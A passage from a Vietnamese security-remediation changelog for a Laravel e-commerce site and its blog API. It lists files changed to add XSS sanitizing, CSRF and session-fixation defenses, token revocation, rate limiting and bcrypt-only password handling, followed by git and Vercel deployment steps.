| 15 | [`app/Http/Controllers/BlogController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/BlogController.php)<br>[`routes/web.php`](file:///c:/xampp/htdocs/kkm_clean/routes/web.php) | Cập nhật | • `#region Proxy Phục vụ Hình ảnh Blog (Ẩn 100% URL API Backend khỏi F12 Trình duyệt)`<br>• Thêm route `GET /blog/images/{filename}` và hàm `serveImage()`. | Phục vụ toàn bộ hình ảnh blog dưới tên miền của Laravel để người dùng/hacker bấm F12 không thể biết địa chỉ máy chủ API Backend. |
| 16 | [`resources/views/blog/show.blade.php`](file:///c:/xampp/htdocs/kkm_clean/resources/views/blog/show.blade.php)<br>[`resources/views/blog/index.blade.php`](file:///c:/xampp/htdocs/kkm_clean/resources/views/blog/index.blade.php) | Cập nhật | • `#region Khử trùng Dữ liệu Client-side & Nạp Bài Viết Tiếp Theo (Chống DOM XSS)`<br>• Bổ sung `cleanUrl()` và `sanitizeSafeUrl()`. | Ngăn chặn lỗ hổng DOM XSS qua thuộc tính `author_avatar` và `url` trên danh sách blog và khi cuộn trang đọc bài viết tiếp theo. |
| 17 | [`app/Services/Security/TokenSecurityService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php) | Cập nhật | • `#region Xác thực Chữ ký, Hạn dùng & Kiểm tra Danh sách Thu hồi (Token Blacklist)`<br>• `#region Phân giải Định danh Người dùng & Bảo vệ Chống Tấn công Cross-Origin CSRF trên /api (KKM-SEC-03)`<br>• `#region Trích xuất Token An toàn (Chặn Rò rỉ Token qua URL Query String)` | Thu hồi JWT tức thì khi đăng xuất (`revokeToken`), chống tấn công Cross-Origin CSRF (kể cả khi ẩn `Referer` nhờ `Sec-Fetch-Site`), và cấm nhận `auth_token` qua URL query. |
| 18 | [`app/Http/Controllers/AuthController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AuthController.php)<br>[`app/Http/Controllers/AdminController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AdminController.php) | Cập nhật | • `#region Giao diện Xác thực Web & Đăng xuất Thu hồi Token`<br>• `#region API Xác thực Khách hàng (Chống Session Fixation & Cấp phát JWT)`<br>• Gọi `session()->regenerate()` và `tokenService->revokeToken()`. | Ngăn chặn tấn công Session Fixation khi đăng nhập và vô hiệu hóa ngay lập tức JWT Token khi người dùng/Admin đăng xuất. |
| 19 | [`app/Services/PaymentService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/PaymentService.php)<br>[`app/Http/Controllers/PaymentController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/PaymentController.php) | Cập nhật | • `#region Kiểm tra & Tra cứu Thanh toán Tự động SePay (Khóa Chế độ Mock trên Production)`<br>• `#region Xử lý & Xác thực Chữ ký Webhook SePay (Timing-Safe Comparison)` | Khóa cứng chế độ `mock` ngoài môi trường `local`/`testing` và dùng `hash_equals()` để xác thực chữ ký Webhook SePay an toàn thời gian. |
| 20 | [`config/services.php`](file:///c:/xampp/htdocs/kkm_clean/config/services.php), [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env), [`.env.example`](file:///c:/xampp/htdocs/kkm_clean/.env.example), [`.gitignore`](file:///c:/xampp/htdocs/kkm_clean/.gitignore) | Cập nhật | • `#region Cấu hình Bảo mật KKM Blog Microservice API`<br>• `#region Cấu hình Cổng Thanh toán & Xác thực Webhook SePay`<br>• Xoay vòng mã `BLOG_API_KEY` mới và chặn `.env.*`, `blog-api/.env*`. | Quản lý khóa bí mật chuẩn Production, thay thế khóa cũ đã lộ và ngăn chặn rò rỉ file môi trường lên Git. |
| 21 | [`app/Http/Controllers/ApiController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/ApiController.php) | Cập nhật | • `#region Điều phối Yêu cầu API Gateway (Chặn Thao tác Biến đổi Dữ liệu qua HTTP GET - KKM-SEC-01)`<br>• Kiểm tra `$postOnlyActions` và `!$request->isMethod('post')` trả về HTTP `405`. | Chặn đứng việc kích hoạt xóa đơn hàng, xóa khách hàng, đặt hàng hoặc đổi trạng thái đơn qua phương thức `GET` / thẻ `<img>`. |
| 22 | [`app/Http/Middleware/RateLimitApi.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Middleware/RateLimitApi.php) | Cập nhật | • `#region Giới hạn Tần suất Gọi API Phân tách theo Action (Chống Brute-Force & DoS - KKM-SEC-02)`<br>• Tách khóa bộ đếm theo `api_rate_limit:<ip>:<route>:<action>`. | Ngăn chặn tình trạng duyệt sản phẩm nhiều lần làm đầy bộ đếm và gây khóa nhầm chức năng Đăng nhập/Đăng ký (`429 Too Many Requests`). |
| 23 | [`config/app.php`](file:///c:/xampp/htdocs/kkm_clean/config/app.php)<br>[`config/session.php`](file:///c:/xampp/htdocs/kkm_clean/config/session.php) | Cập nhật | • `#region Khóa Cứng Chế độ Debug (Chống Rò rỉ Stack Trace trên Production - KKM-SEC-04)`<br>• `#region Cấu hình Cờ Bảo mật Cookie Phiên (Secure, HttpOnly, SameSite - KKM-SEC-05)` | Tự động cưỡng bức `debug = false` và bật cờ `Secure` cho Cookie khi chạy trên môi trường `production` hoặc `https://`. |
| 24 | [`app/Services/UserService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/UserService.php) | Cập nhật | • `#region Xác thực & Quản lý Tài khoản Khách hàng (Chuẩn hóa Mật khẩu Bcrypt - KKM-SEC-10)`<br>• Xóa bỏ hoàn toàn nhánh so sánh Plain-Text và `md5()`. | Chỉ chấp nhận mật khẩu băm chuẩn Bcrypt/Argon2 và tự động nâng cấp vòng băm qua `Hash::needsRehash()`. |

---

## Hướng Dẫn Đồng Bộ & Triển Khai Lên Vercel

1. **Đẩy mã nguồn đã nâng cấp lên GitHub:**
   ```bash
   git add .
   git commit -m "Security V2: Complete 10 security fixes across Blog API & Laravel E-Commerce"
   git push
   ```
2. **Thiết lập Biến Môi Trường trên Vercel Dashboard:**
   * Truy cập [vercel.com](https://vercel.com) $\rightarrow$ Mở dự án **KKM Blog API** $\rightarrow$ **Settings** $\rightarrow$ **Environment Variables**.
   * Cập nhật biến `BLOG_API_KEY` trùng khớp với khóa mới vừa được xoay vòng trong file `.env` của Laravel (không dùng lại khóa cũ):
     * **Name:** `BLOG_API_KEY`
     * **Value:** `<SAO_CHÉP_GIÁ_TRỊ_BLOG_API_KEY_TRONG_FILE_.ENV_CỦA_BẠN>`
   * Bấm **Save** và chọn **Redeploy** để kích hoạt phiên bản V2.
